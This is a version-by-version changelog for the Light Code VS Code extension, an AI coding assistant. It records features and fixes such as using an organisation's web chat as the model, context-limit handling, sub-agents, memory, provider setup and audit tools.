# light-code-vscode

## 0.300.1

- **Web chat: an answer with a code block in it no longer fails** with "Chrome returned something unexpected". The reply was taken to end at the code block's own ``` marks, so the web chat failed as an assistant as soon as it wrote code.

## 0.300.0

- **Web chat: follows the model you select on its page.** Change the model in the web chat's Chrome and Light Code's next question goes to that one, with nothing to set here. It is on until you choose a model in Settings → Agents → Web chat; pick **Follow the web chat page** there to go back to it. It holds for every chat, except one that has picked a web chat model of its own. When the page's words cannot be matched to a model, the last one is kept and the panel says why.
- **Web chat: a picker showing your organisation's own model names is recognised,** once those models are known.

## 0.299.0

- **Web chat: no more handoffs at 100k.** For a model Light Code does not know, 100k was only a guess, but chats were handed off at it and no setting raised it. Now an unknown limit is not a limit: the chat carries on until the web chat itself says it is full. **Context limit (tokens)** in Settings → Agents → Web chat sets it by hand for every model of the web chat, and a size set on the provider holds whichever of its models a chat uses.
- **Web chat: its models are found, and can be changed.** **Find models** reads the list the page loads, or opens the page's own model picker. The model is then changed in the request where the request names it, or chosen in that picker before each question where it does not. A window that already had the web chat open now follows a change made in another.
- **Web chat: the assistant can fix the setup.** **Fix with the assistant…** has it study the page, correct the setup with your approval, check it with one question and undo what does not work.

## 0.298.0

- **A scheduled prompt can send email from your Outlook,** for a status report nobody has to press Send on. Tick `outlook_send_email` on the schedule and say who it may email; saving is the approval. It writes to those addresses only, never sends the same message twice in a run, and Outlook has to be open. A chat still only drafts. The permission never travels in an exported settings file.

## 0.297.0

- **The context limit of every model is learned and remembered.** When a model refuses a chat as too long, its real limit is kept and used in every later chat, on any provider: for the token bar, automatic handoff and compaction, and specialists. How it counts tokens is remembered too, so a new chat's first estimate is close. If the server later reports or takes a different size, that wins. It also corrects a size you set by hand. On by default; the switch is in the opened token bar.
- **The token bar shows the right limit.** It follows the model you choose at once, says "limit not known yet" instead of a guess, and, opened, says where the limit comes from. **Forget it** there drops a learned one.

## 0.296.0

- **Web chat: a full conversation starts a new one.** The web chat has a length limit too. While it drives a chat with **Hand off automatically** ticked, reaching that limit writes a handoff, starts a new chat here and a new conversation there, and carries on by itself, files included. Unticked, it stops and says what to do. The length it refused is remembered, so the next chat hands off in time.
- **Web chat: a new chat here is a new conversation there.** And when a question to the web chat meets a full conversation, a new one is started and given what this chat had already asked and been told.
- **Automatic handoff works in a long first task too,** not only once you have sent a second message, for every model. Your own words are carried over whole however many handoffs follow one another. After five in a row with nothing from you it waits.

## 0.295.0

- **Web chat: files it does not take are now sent in words.** When the web chat's page refuses an attachment, this computer reads it instead: a document goes as its text, a picture as a full description by your vision model (or your chat model, if it sees images). It works for questions to the web chat and while the web chat drives a chat, and the chat says which files went that way. Only a file that cannot be put into words is left out.

## 0.294.0

- **Fixed: the Auditor and Anti Hallucinator could miss a chat's first reply** when it came before they had finished starting. It is reviewed now.

## 0.293.0

- The web chat set up here is now used the same way by Fire Open Code: the Chrome server it needs is kept with the setup, so Fire Open Code no longer opens a blank Chrome of its own.

## 0.292.0

- **The web chat's "Assessing requirements", "Validating logic" lines are thinking, not the reply.** Some models write such headings and notes about their own work into the answer itself. They now go into the folded thought process, however the web chat sends them, and no longer appear in `ask_web_chat` answers.

## 0.291.0

- **Tidier chats when the web chat drives.** What the model says before each step, its thinking, and the web chat's progress notes ("Searching…") now go into the folded thought process. Replies show only the answer.
- **Different models in the web chat.** A chat it drives can pick one under the message box. Add them in Settings → Agents → Web chat: press **Capture again** with the other model selected there, or type names under **Other models to choose from**. A chosen model is now also used where the request names it in another place, and for messages sent through the chat window. Tool calls are understood in the ways different models write them.
- **Several chats can use the web chat at the same time.** Before, a second window was refused because the web chat's Chrome was already open. Now it goes through the chat that has it open, and up to four questions are answered at once, each in its own tab where it needs one. Nothing has to be released. Update every window, as an older one cannot share this way.

## 0.290.0

- **Your organisation's web chat as the coding assistant.** Settings → Agents → Web chat → **Use it as this chat's model**: the model behind it reads files, makes changes and runs commands with Light Code's tools, with the usual approvals. **Test as a coding assistant** checks first that it can. **Attach anything** to such a chat - pictures, PDFs, Office files - and it goes into the web chat with your message. Everything the chat works with is sent to the web chat at every step, so check that your organisation allows it.

## 0.289.0

- **Mutual TLS providers use the certificate in Settings → Network.** A provider signing in with mutual TLS and a token ignored it and looked only at its own certificate boxes, and its token request ignored the CA and "skip verification" there. Leave the boxes on the provider empty to use the Network certificate; Test Connection says which one it loaded.
- **Addresses of a gateway's own** (Settings → Providers → **Addresses**): where the model list is read and where chats are sent, when they are not the usual paths on the base URL, and which fields hold the models.
- **Set a provider up from your wiki.** Give the assistant your gateway's documentation and ask. You approve the settings and type the secrets into a password box it never sees; it then tests the certificate, sign-in, model list and a short chat, and corrects itself from what the server answers.
- **Save a provider half set up, and let the assistant finish it.** **Save unfinished** keeps what you have entered, secrets included, and lists what is still needed; nothing uses it until it is complete. **Finish with the assistant…** there, or **Fix with the assistant…** on a provider that does not work, takes your wiki page: it checks what you entered against the page and the server's answers, and changes only what is missing or wrong, with your approval.
- **A refused save keeps the form open** and says why there, instead of closing it.
- **Fixed: editing a provider no longer drops its Thinking setting.**
- **Client ID and secret as an HTTP Basic header**, for a token address that wants them there.
- **Fixed: a provider that signs in with a header lost its stored value** when it was opened and tested or saved again. If one stopped working, type its value once more.
- **Fixed: saving a provider in Settings no longer drops** extra headers, temperature and other fields written in the settings file.

## 0.288.0

- **A provider and model for one chat only.** Tick **This chat only** beside them under the message box, then choose: that chat uses its own from then on, through restarts, handoffs and new conversations in it, and your other chats keep theirs. Untick it to follow the shared choice again.
- **Picks stays as set** when a scheduled run borrows the chat, or the app restarts before the chat's first message.

## 0.287.0

- **Read-only OpenSearch connections.** Tick **Read-only: for reference and querying** on a connection in Settings → Search. The assistant can search it beside your main connection - it is told each one's name and indexes - and Light Code never adds, changes or deletes anything in it: a write is refused before it is sent, whatever asked for it, and API requests to that server that would change something are refused too. Usage, team reviews, the Auditor's record and everything else Light Code keeps in OpenSearch go only to connections that are not read-only.

## 0.286.0

- **Files can be attached to the web chat.** Ask for it in plain words: up to 10 files, put into the chat page in your Chrome the way it takes them (its file picker, attach button, drop or paste), and sent once they are uploaded. The approval lists each file. For a web chat that takes no files, a file's text can go in the question instead - Word, Excel and PDF included. If the page takes no file or turns one down, nothing is sent.
- **Files go only where you allow.** An upload the page tries to make to a site other than its own or the approved backend's is stopped and named in Settings → Agents → Web chat → **Files**, for you to allow or not. **Test a file** there checks that the model can read an attached file.

## 0.285.0

- **The web chat is waited for as long as it thinks.** A high-thinking model was given up on after a minute, and the question was then sent a second time through the chat window. Light Code now starts the question and checks on it: up to 30 minutes, or what you choose in Settings → Agents → Web chat → **Wait for an answer up to** (up to 4 hours). A question that reached the web chat is never sent again.
- **An answer that came late can be read.** Tell the assistant the web chat has answered, and it reads it (`read_web_chat`) without sending anything - from the reply, or from what the web chat tab shows. A "Thinking…" that sits still on the page is no longer taken for the answer.
- **The web chat is always visible in the chat**: the question and the answer stay open, and the answer appears as it is written, with how long it has been thinking.
- **Its documents and code go straight into files.** `save_web_chat_answer` writes the answer, or one of its code blocks, exactly as written, with the usual diff to approve - the assistant no longer has to copy it out.
- **The web chat can be the expert**, or any other role: Settings → Agents → Roles. It sees only the question, and you approve the exact text each time.
- **Claude can be switched off**: untick **Use the Claude command line** in Settings → Agents. No `ask_claude`, no role, and nothing of it is started.

## 0.284.0

- **The Auditor is on by default**, in every project, and reviews with **the model you chat with**, following it when you change it. Settings → Project → Auditor: choose another model, **Record only** (no reviews, so no extra requests), or untick **Audit this project**. A project where it was saved as off stays off. An Auditor that was on with no model chosen used to record only; it now reviews with the chat's model unless you choose Record only.
- **On by default, the record stays on this machine.** Nothing goes to OpenSearch until you tick "Also record in my own OpenSearch index"; an Auditor you had switched on yourself keeps writing there as before. The Anti Hallucinator is unchanged: off until you switch it on.
- **A new chat keeps its strategy when you start it the moment a reply ends.** The finished chat was still being saved, and that late save removed the strategy the new chat had just stored, so it was gone after a reload. A session that had been closed could also write its old strategy back over one you had since changed or stopped.

## 0.283.0

- **The Auditor reviews without Fire Code, and with an older one.** Reviewing (and the Anti Hallucinator, and specialists in their own process) runs on the Rust helper this package carries. With Fire Code installed, its helper was used instead - and an older Fire Code's cannot review, so the Auditor fell back to recording only. Light Code now uses its own copy whenever the other cannot.

## 0.282.0

- **The assistant now learns from you.** When you correct it or tell it something worth keeping ("no, we use pnpm", "I am in the payments team"), it keeps it with its new `learn` tool - for this codebase, or for everywhere (every codebase, chat and product on this computer). Nothing is asked first: each learning shows in the chat as a **Learned** line with **Undo**. Settings → Project → **Memory** lists all of it with who added each, and you can add your own to either scope. It may correct its own earlier learnings, never one you wrote.
- **Reminded at the right time.** Besides the remembered guidance in its instructions, the learnings that bear on **your message** are given with it, the ones that bear on **a step** - a command, an edit, a failure - are put in front of that step's result (so "use pnpm" reaches it just as it runs `npm install`), and **searches** get the ones matching the query. Each at most once per message, and only on a fair match. `recall` lets it search the memory itself.
- **Searched by meaning once an embedding model is set** (Settings → Search): embedded into your OpenSearch connection when there is one, else Fire Code's local Qdrant, started for it. Before that, or when the store does not answer, it is searched by words and nothing is lost - the memory files are the record. The Memory panel says where it is indexed and can switch the embedding off.

## 0.281.0

- **Fewer start-up checks:** Package checks are remembered per module now. Each codebase's Python tools import a different set of modules, and the answers used to be kept for the exact list asked, so a check made for one codebase never helped another. git and the expert's command line are looked for once per settings folder, not once per window.

## 0.280.0

- **The vision model and speech model panels have their own Export… and Import…**, like the decision model and reranker.

## 0.279.0

- **Pictures in the chat.** The assistant can show you a picture - a screenshot it took, a marked-up tutorial step, a skill's pictures (`show_image`, or `![caption](path)` in a reply). Pictures you attach stay visible in your sent message (it used to say "[2 image(s) attached]"), and pictures a tool returns are shown under it. Click one to see it full size. A picture is read from disk when it is drawn, under the same rules as reading a file - the workspace, the folders Light Code may read, the blocked-file list - and pictures from the web are never fetched.
- **Pictures in skills.** Settings → Skills → **Preview** shows a skill's text with its pictures in place; **Add pictures…** adds screenshots or diagrams from a file, a paste or a drop, each with a caption and a description that is written into the skill. The assistant can do the same with the new `add_skill_images` (it asks first, showing the change), and when it reads a skill that has pictures it is told which, so it can show them to you.
- **Walking Fire Code's and VS Code's screens for a tutorial** (Windows): `ui_controls` lists a window's buttons, tabs and menu items; `ui_action` presses, selects, toggles, expands, scrolls to, hovers over or clicks one by its name, so the assistant can step through the screens, screenshot each step and mark it up. Only Fire Code, Fire Open Code and VS Code windows - every other program is refused. The control's own accessibility action first; a mouse click only after the window is in front and the point is checked to belong to that control. It never types, every action asks first (Always allow is yours to give), and scheduled runs cannot use it. Needs Fire Code 0.167.0's helper, or this extension's own.

## 0.278.0

- **Select all and Select none** in the export and import chooser (Settings → Providers → Share settings).
- **Export and import in the Decision model and Reranker sections themselves**: **Export…** saves just that seat's settings with the provider it uses (never its key); **Import…** takes a colleague's, and you can keep the provider from the file or use one of yours - the model name stays the one exported.
- **Chats start without checking again**: measured with a real preparation and chats on one shared folder, a chat read every skill folder six to eight times as it started (the schedule list reloaded skills on every MCP and tool change); now a couple of times at most. And what was found about uv and the environment's packages stays valid while uv's file and the packages are unchanged, instead of expiring after a day - so a chat started days after Fire Code opened does not check again. `LIGHT_CODE_STARTUP_TRACE=1` names every start-up step with its time in the log.

## 0.277.0

- **Choose the Auditor's index, or an alias**: Settings → Project → Auditor, under "Also record in my own OpenSearch index" - type to search the connection's indexes and aliases (aliases marked) or pick one, and choose the connection when there are several. Blank is your own `light-code-audit-<you>`. An existing alias is written through its write index, and one with none says so.
- **The Auditor records every agent's work, not only the chat's**, each under its own name: specialists and sub-agents (question, answer, every tool call with its approval and result), the monitoring agent of an alert feed (its batch, steps, tools, decisions and the decision model's confirmations), each monitor's check, monitoring explanations and triage, and the agentic workspace (Jira's queue when it changes, issues given to the agent, work orders, messages between issue chats, the setup checked before Turn On). The danger rules apply to all of them; the Anti Hallucinator still watches only the chat's own agent.

## 0.276.0

- The built-in help guides setting up Fire Code's alert monitoring - what is required, what a decision model, a local Qdrant meanings cache, the team history and skills each add, why, and what works without them - and describes the alert tools, the same-alert rule and the decision model confirming every monitoring-agent change.
- With a decision model set up, Fire Code's monitoring agent has every change it proposes confirmed (any level, not only problems), and alike alerts are judged "same problem" for every alert.

## 0.275.0

- **Each special agent exports on its own.** Share settings → Export now lists the **decision model**, the **reranker**, the **vision model** and the **speech model** as separate sections, each carrying the provider it uses (address, never its key) and its model name. So a decision model whose request format the assistant worked out on one machine can be passed on alone, and colleagues need not work it out again. On import each asks which provider holds it - the one in the file, or one of your own - and keeps the model name as exported either way.
- Fixed: importing a decision model or reranker setup never saved the provider it carried, so the seat pointed at a provider that was not there.
- The built-in help describes Fire Code's alert search, who looked at an alert, a feed's codebase and its monitoring agent (including clearing problems that are over and snoozing usual ones), and the per-agent export; the monitoring agent's skill and tools.

## 0.274.0

- **Screenshots for tutorials.** Two new tools. `screen_capture` takes a screenshot of a window (by its title), the whole screen or a region and saves it as a PNG; for a window it also records every named control - buttons, tabs, fields - and where it is, read from Windows UI Automation. `annotate_image` marks a screenshot up: a red (or any colour) box around a button, numbered steps, arrows, text callouts, darkening everything else, blurring private details, cropping - each marker placed on a control by its name, so it lands exactly. Badges and callouts go where they cover the fewest other controls. Windows only; each capture asks first; never in scheduled runs.

## 0.273.0

- **How full the search connections are**: Settings → Search → **Storage** shows, for each OpenSearch connection, the disk its nodes have - used and available, coloured green, amber (75%) or red (90%) - what its indexes take and the biggest of them, and how much the local Qdrant's folder takes with the room left on its drive. Read only; Refresh asks again.

## 0.272.0

- Two windows starting at once no longer both create Light Code's private Python environment: one creates it, the other waits and uses it.
- The built-in help describes Fire Code's alert tables and cell highlights, the agent's repair of an alert's display, and groups as folders.

## 0.271.0

- Light Code's built-in help describes Fire Code's new alert feeds, monitoring groups and one settings file for every codebase. Nothing else changes in VS Code.

## 0.270.0

- **No PowerShell any more.** Excel, Outlook, the Teams Enter keypress and Kerberos/NTLM (`negotiate`) requests used to run in a hidden Windows PowerShell, which some security software flagged. They now run in Light Code's own Rust helper (`fire-fs.exe`, already in the Windows package), using Windows' COM and WinHTTP directly. Everything works as before; nothing to configure. PowerShell runs only when you choose it yourself - as the shell for commands, or a `.ps1` startup script in Fire Code.

## 0.269.0

- **The Light Code feature page is up to date**: asking for a Confluence page about Light Code or Fire Code now covers the decision model and **Picks**, the reranker, setting both up from your documentation, slow-reply notes, Fire Code's acceptance tests and Fire Open Code. The README says the same.

## 0.268.0

- **The assistant writes the whole request shape for the decision model and the reranker, item shapes included.** Some deployments want lists in a shape of their own - choices as `[{"value", "description"}]`, score levels as `[{"label", "description"}]`. A format can now shape each item: `{"$each": "choices", "as": {"value": "{{key}}", "description": "{{description}}"}}` (or `$object` for an object keyed per item), and yes/no, choice and score questions each offer `choices` and `score_levels` lists to shape. An answer given as a list of objects (`[{"value": ..., "probability": ...}]`) is read by name, and the fields can be named. Data only - nothing in a format runs code.

## 0.267.0

- **Export the decision model and reranker setup for the team.** Settings → Export → **Decision model and reranker** carries both, with the request format the assistant worked out, the endpoints, the model, and the provider profile each uses - including its base URL, such as your office's own address. Importing adds those providers to the colleague's own, replacing only one with the same id; the API key is entered once under Providers.
- **A slow reply says why.** When a reply takes 15 seconds or more to start, a line under it says whether Light Code's own preparation took the time (and which steps: MCP servers, Python tools, skills…) or the model's server did. Nothing has to leave the office to find out.

## 0.266.0

- **Decision model (D3, vllm-sr): fixed against its documentation.** A base URL without /v1 is now asked at `/v1/systemone` (then `/systemone`), a score's levels are read by number as D3 answers them, and a refusal (HTTP 400 or 422) shows the server's own words instead of the status alone.
- **The assistant can set up the decision model and the reranker from your documentation.** When a deployment expects a payload of its own, give the assistant its documentation and ask. It tries request formats (`test_decision_model_format`, `test_reranker_format` - nothing saved, the server's reply shown each time), then saves the one that works (`setup_decision_model`, `setup_reranker`). Saving always asks you, shows the format before and after, and runs the test again first. The panels say when such a format is in use, with **Forget it**.
- **Reranker under Settings → Agents too**, beside the decision model. **With only a reranker, Picks works**: it suggests the best two skills and tools for each request that score at least 0.5 (adjustable).

## 0.265.0

- **Short branch folders.** A new branch folder is named by the branch's Jira key (`PAY-1234`), or the branch name when it is short, or its last part cut to 20 characters - never the whole long branch name, which made paths long enough for Python libraries with deep folders to fail on Windows' 260-character limit. The full branch name is still shown, and its tooltip gives the folder. Existing folders keep their names.

## 0.264.0

- **Stop stops.** Pressing Stop ends the turn within a few seconds whatever is running: an MCP server is sent a cancellation, a Python tool's worker is ended (it starts again on the next call), and a tool that still has not stopped after three seconds is left to finish in the background - the chat says so. It used to wait for the tool, which could take minutes or need a restart.
- **New chats start faster with Python tools.** Where uv is and which packages the tools lack are found once and shared by the codebase's chats, instead of two program starts in every new or woken chat; checked again whenever a package is installed or removed.

## 0.263.0

- **MCP servers that stop are shown as stopped.** A server that exited used to keep showing as connected while every call to it failed; the MCP tab now says it stopped, with Restart.

## 0.259.0

- **Charts can be copied and saved.** Every chart now has Copy image, Copy SVG, Save SVG and Save PNG, as diagrams did; diagrams gain Copy image. The saved chart is on white with its title, legend and numbers, ready for a document or slide.
- **Ask for a picture file.** "Save that chart as reports/sales.png" works: the assistant saves a chart or technical diagram as PNG or SVG (`save_picture`), and can then attach it to an email, a Jira issue or a Confluence page.

## 0.258.0

- **Import from OpenCode.** Settings → Providers: if you use OpenCode on this computer, bring in its providers (with their keys), MCP servers and skills. It only adds - nothing already set up here is replaced - and OpenCode's own files are never changed. Its TypeScript tools can be rewritten in Python by the assistant on request.

## 0.253.0

- **Read a program paused in IntelliJ or PyCharm.** With the Light Code plugin (0.4.79) installed in the IDE, Fire Code, Fire Open Code and the Light Code host read its paused debug session - call stack, variables, a variable opened up - and evaluate an expression you approve, as they already did for VS Code.
- **Branch folders get the IDE's `.idea` settings too**, beside `.vscode` (leaving out `workspace.xml` and `shelf`, which belong to one checkout).
- Groundwork for Fire Open Code: OpenCode sessions followed live, models from your providers, MCP servers from other apps onboarded. No change in VS Code itself.
## 0.252.0

- **Sub-agents show over the message box.** Once the assistant uses sub-agents, a panel lists each one: its name and model, the job it was given, the tool it is using now, steps, tokens and time. Open a row for the whole job and the start of its report.
- **Read-only skills.** Settings → Skills → Read-only skills: folders (a network share works) and indexes on any search connection - OpenSearch included, on a connection of its own if you like. Your agent uses them; nothing here changes them, and they are never sent to the team pool. An index is read now and every 30 minutes.
- **Fixed:** saving the skills folder replaced the whole skills setting, and could write every loaded folder - bucket copies included - into the list of folders to read.

## 0.251.0

- **Branch folders get your VS Code settings.** A branch folder (a branch chat in Fire Code, or Open Branch in New Window in VS Code) holds only what git tracks, so an uncommitted `.vscode` folder - settings, launch and debug configurations, tasks - was missing and had to be copied by hand. When a branch folder has no `.vscode`, the main checkout's is now copied in as the folder is opened, including branch folders made before this release. A branch folder that already has its own `.vscode` (committed, or one you made) is left alone. To switch it off, set `"branches": { "copyVscode": false }` in the settings file.

## 0.250.0

- **Two Confluence pages built in: one about Light Code, one about Fire Code.** Ask for a page describing either, or an onboarding page for colleagues, and it is written from Light Code's own handbook as one designed page: a short pitch, six highlights, a table of what only it does (not built in to OpenCode or Roo Code), every area in a collapsed section, and Get started with the right install steps. Built to work the same whichever model writes it. For onboarding it can add this computer's providers and connections (names, addresses and models - never a key) and what it read from the internal wiki pages you name. The whole page is shown to you before it is published. Ask "what can Light Code do" for the same overview in the chat.

## 0.249.0

- **Qdrant on this computer, from Fire Code.** Where Fire Code is installed, Settings → Search → **Local Qdrant (Fire Code)** runs its bundled Qdrant for vector search with nothing else to install - add it as a search connection, or index mail into it - and lets you choose the folder for its vector files. Loopback only, with its own key and telemetry off; started when first needed, shared by your windows, stopped after a while unused.
- **Token use per Jira issue, recorded in Jira** (agentic workspace, Fire Code). Choose a number field for the total and a text field for the detail under **Token use** in the workspace settings - each a searchable list of Jira's fields of that kind, checked by Turn On. Every request the work makes is counted for its issue: the chat, its specialists and its sub-agents, by model and by agent. When the work is reported done, a form shows the exact values, written only if you say yes: the total to the number field, and the detail as JSON to the text field - or, with OpenSearch in the project, the full record to the index `light-code-work-<project>` and its id to the text field.
- **During agentic work, the plan and a draft email no longer ask.** Once you said yes to the work, creating or updating the plan, marking progress, and opening an Outlook draft or an email on screen go ahead without another approval - you still press Send.
- **Specialists' token use is counted** on the usage dashboard too - the in-process ones and those in their own process.

## 0.248.0

- **Sub-agents.** In any chat, whenever it judges they help, the assistant can now create helpers for itself with `run_subagents` - each with one job, its own context and a model - that work at the same time and report back, so only their reports come into the chat. Their models are your choice: **the assistant picks** one per job (from the chat's own model, the role seats under Agents, and the models of the providers you tick, each shown with its context size and whether it reads images), **the same model as the chat**, or **the role seats** you set up under Agents. A sub-agent may read and search freely; when allowed, every file change and every command it makes is asked of you with its name on the prompt. Up to 8 at once (4 by default), never in a scheduled run. On by default; Settings → Agents → **Sub-agents** switches it off and sets the models.
- **The Thinking slider finds the model however its name is written.** The family is found anywhere in the name (`gw-glm-latest`, `office_qwen3.6`, `moonshotai/Kimi-K2.5`), and the version is read loosely (`5.3`, `5_3`, `5p3`; a size like `-32b` is never taken for one). A GLM or Kimi name with no version, such as `glm-latest`, now offers every step - Off / Low / High / Max - instead of only On/Off.
- **Kimi has its own levels.** K2, K2.5 and K2.6 Off/On (sent as both `thinking` and `enable_thinking`); K3 and later always think, Low / High / Max; the K2-Thinking build has nothing to adjust, so no slider.
- **Bitbucket project and repository HTTP access tokens are recognised.** Test connection said Bitbucket "did not recognize the token" for them, because its who-am-I answers nothing for a token not tied to a person; the sign-in is now confirmed from an ordinary REST call. And **Use git's sign-in instead of a token** (Settings → DevOps → Bitbucket) uses the credentials git already pushes with, asked of git without prompting and kept only in memory.
- **Outlook works with many chats open.** Every Fire Code chat and VS Code window has its own Outlook helper, and they asked Outlook all at once - it refused them as busy and the folder list came back empty. They now take turns, one Outlook request at a time on this computer; the mailbox's folder tree is walked once and shared by all of them; and a codebase's chats share one mail index, synced by one of them at a time.
- **Images and Thinking are remembered per provider and model.** What you last chose under the message box for a model is applied whenever that model is selected on that provider - in every VS Code window, every Fire Code chat and codebase (even one with its own settings file) and the Node host. A model no longer keeps a Thinking level it only carried over from the model chosen before it.

## 0.247.0

- **The Thinking slider offers each model's own levels.** Gemini, GLM and Qwen are recognised by how the model's name starts, and the slider shows the levels each actually has (from their documentation): **Gemini** 2.5 Flash Off–High (2.5 Pro without Off), 3 Pro Low/High, 3.1 Pro Low/Medium/High, Flash and Flash-Lite Minimal–High, Gemini 4 Low/Medium/High plus Extra high on Neon and Hydrogen - Gemini 3 and later always think, so they have no Off; **GLM** 4.5–5.1 Off/On, 5.2 Off/High/Max, 5.3 and later Low/High/Max (they always think); **Qwen** 3, 3.5 and 3.6 Off/Low/Medium/High, where Low and Medium cap the thinking with vLLM's thinking_token_budget, and the 2507 Thinking builds and QwQ Low/Medium/High. Claude and OpenAI's reasoning models keep Off–High; Kimi and Gemma 4 keep Off/On; **any other model now gets Off/On** too. Model default still sends nothing. A level a model does not have is sent as its nearest, and a server that refuses a level it does not know (an older vLLM takes only low, medium and high) is asked again without it and remembered, so the chat carries on at its default.

## 0.246.0

- **Every chat can use the one open web chat session.** Only one chat can hold the Chrome session that ask_web_chat uses, so the other Fire Code tabs and VS Code windows could not consult the web chat. The chat whose web chat server is connected now shares it with the rest on this PC, through a local pipe only this Windows user can use; questions are answered one at a time, and each chat still asks you to approve its exact question.
- **Sending skills to the team no longer sometimes sends them all.** When the pool's stored text could not be read back (some OpenSearch clusters refuse the read), every skill looked new. Skills are now compared with what this machine last sent, a skill missing from the pool is still sent, and the result names each skill sent and why.
- **The Thinking slider shows for GLM however its name is spelled, and for Gemma 4.** It was hidden for GLM when a gateway spelled the name differently ("GLM_5.3", "glm-latest", no version); any GLM, Qwen, Kimi or Gemma name now gets On / Off unless it plainly says an old version (Qwen 2, GLM 4, Gemma 3). Gemma 4's thinking is switched with enable_thinking, like Qwen's.
- **Speech to text.** Settings → Agents → **Speech model**: choose a model that understands speech (Whisper, Gemma 4 E2B/E4B, a Qwen Omni or Audio model). A microphone button then appears beside the attach button whenever a microphone is connected: click, speak, click again, and the words go into the message box to check and send. Optionally the chat model tidies them into a clear request first. **Test speech model** checks the model accepts audio. In Fire Code and the browser version; VS Code does not let extension panels use the microphone, so there use Windows voice typing (Win+H).

## 0.245.0

- **Sending skills to the team sends only new and changed ones.** Settings → Project → Team skills: each skill is compared with the copy already in the pool, and only those new or edited since are embedded and sent; the result says how many were already up to date. Everything is sent when the embedding model changed since the last send, or with the new **Send all again** button.

## 0.244.0

- **A Thinking slider beside the model picker.** A **Thinking** button under the message box shows the selected model's level; click it for a vertical slider - Off / Low / Medium / High, or Off / On for models that only switch thinking on or off (Qwen, GLM, Kimi K2.5) - and Model default to send nothing. Hidden automatically for models with nothing to adjust, and kept per model. Settings → Providers can correct the rule for a model ("Thinking can be adjusted").
- **The Providers form's thinking parameter now defaults to "Automatic, by model"**: enable_thinking for GLM and Qwen, thinking for Kimi, reasoning_effort for the rest. It used to always save reasoning_effort, which vLLM ignores for GLM, Kimi and Qwen - so a Thinking level set there had no effect on them.

## 0.243.0

- **Image support per model, not per provider.** An **Images** box beside the model picker under the message box says whether the selected model reads images; tick or untick it when Light Code's guess is wrong for your deployment, and it is kept for that model only - other models on the same provider are unaffected. Settings → Providers' "Supports images" box works the same way, per model. Specialists and other seats on another model use that model's own setting.
- **Fixed: GLM could answer HTTP 400 while Qwen worked.** Since 0.240.0 GLM and Kimi had their earlier reasoning sent back with each request even with Thinking not set on the profile; some servers refuse that field. It is now sent only with Thinking switched on, and if a server refuses it - or the thinking switch Light Code chose for GLM, Kimi or Qwen - the request is asked again without it and that server is remembered for the session. The log says what was refused.

## 0.242.0

- **New MCP tools and your own Python tools benefit too.** A tool call GLM, Kimi or Qwen writes into its reply as text for a tool hidden behind the dispatcher (most MCP and Python tools) is now run through `call_tool` - approved as that tool, as always - instead of being ignored. And `call_tool` accepts the other tool's arguments as JSON text, as these models often send them, instead of refusing the call.

## 0.241.0

- **GLM, Kimi and Qwen are recognised by how the model's name starts**, ignoring case: anything beginning `glm`, `kim` or `qwen` (after any `publisher/` or `gateway:` prefix) gets their tuning - so GLM 6, Qwen 4 or a `-fp8` build needs nothing listed. A name that only contains one of them (`office-qwen`) is not matched.

## 0.240.0

- **Specialists can read images.** With a vision model set, every specialist (Agent team, strategies, `ask_agent`) can use `look_at_image` - including the programmer and tester, which otherwise have no tools, when the question names an image - and the main assistant is told to put the image's path in its question. When the chat model sees images itself, attached images are saved too, so there is a path to hand on.
- **Better with self-hosted GLM, Kimi and Qwen** (vLLM or SGLang):
  - Tool calls the model wrote into its reply as text (`<tool_call>`, Kimi's markers) because the server's tool-call parser was missing are now run - only for tools offered, still approved as usual - instead of the reply just stopping. The log says the parser is probably not set.
  - Thinking on/off is sent in each model's own way (`enable_thinking` for GLM and Qwen, `thinking` for Kimi) when no style is chosen; `reasoning_effort` was ignored by vLLM for them.
  - GLM and Kimi get their reasoning back between tool calls within a turn, as their thinking modes expect.
  - The capability table knows GLM 4.6/4.7/5.x, GLM-V, Kimi K2/K2.5 and Qwen 3.5-3.9 (windows, and which read images - Qwen 3.5+ and Kimi K2.5 do).
  - A short prompt section for each family on its known slips.

## 0.239.0

- **A vision model for a chat model that cannot see images** (Settings → Agents → **Vision model**). Choose a profile and model that reads images (Qwen VL, say) while you chat with one that does not (GLM, say): you can attach screenshots again, and the chat model asks the vision model about them with the new `look_at_image` tool - as many questions as it needs, such as "transcribe the error in the red box exactly". Pictures a tool fetches (Confluence, Excel) are handled the same way instead of being dropped. **Test vision model** shows it a coloured square to prove images reach it.
- **The Anti Hallucinator checks image readings** (on by default with a vision model and the Anti Hallucinator on): when the agent is about to act on text or numbers read from a picture, the picture is looked at again; a wrong detail reaches the agent as a note. At most 3 checks a turn (configurable).
- The Auditor records every image saved, every question asked about one and every check, under "behind the scenes"; the roles report names the vision model.

## 0.238.0

- **The tool and skill search index stays current, and says when it cannot.** Skill folders are watched from the start (they were watched only once the Skills tab had been opened, so a skill added by hand, synced in or written by another chat was sometimes not indexed until something else happened). Only new and changed tools and skills are embedded - one new MCP tool costs one embedding, not the whole catalogue - and several windows or chats on one codebase take turns. **If an update fails**, the chat says so above the message box with the reason, it is retried by itself (1, 5, 15 minutes, then hourly), **Try now** retries at once, Settings → Search shows the last update, and the assistant is told the index may be out of date.
- **Text size and fonts:** Settings → Appearance → **Text** - A− / A+ (or a number) for the text size, and the chat font and code font from the fonts installed on this machine (type to filter, or any name).
- **Model beside the provider** under the message box: the models that provider lists; choosing one changes that profile's model, as Settings → Providers does.

## 0.237.0

- **Fixed: HTTP MCP servers in Fire Code and the Node host** failed with "Streamable HTTP failed: fetch failed ... SSE also failed" while the same server worked in VS Code. The Node host's request wrapper dropped Light Code's own fetch, so the MCP connection fell back to Node's bare fetch - without the Windows certificate store, the certificates from Settings → Network, or the proxy. It now goes out exactly as it does in VS Code, and a failure names the real reason (an untrusted certificate, a refused or reset connection, a name that does not resolve) instead of "fetch failed".
- **Reranker: Address.** Choose **The base URL itself** to send to the profile's base URL with nothing added - for a gateway that gives the reranker its own full address. Automatic now also tries `/score`, the usual paths on the base URL as typed, and the base URL itself, last; a failed Test reranker lists every full address it tried and what each answered.

## 0.236.0

- **Choose the provider, then the model, for every seat:** each specialist role, the decision model, the reranker, the Auditor, the Anti Hallucinator and suggestions while typing now have **Its model** under the provider - from that provider's own list, loaded by itself, or typed. One provider profile serves every seat; no more one profile per model. A seat with no model chosen works as before.
- **The provider form loads its model list by itself** - when it opens on a saved profile, when a preset fills in the address, and after the address or key changes - and the dropdown is always there, saying what it is waiting for. Refresh is only for a list that changed.
- **Suggestions while typing moved to Settings → Project** (from Appearance), with the model chosen the same two-step way.
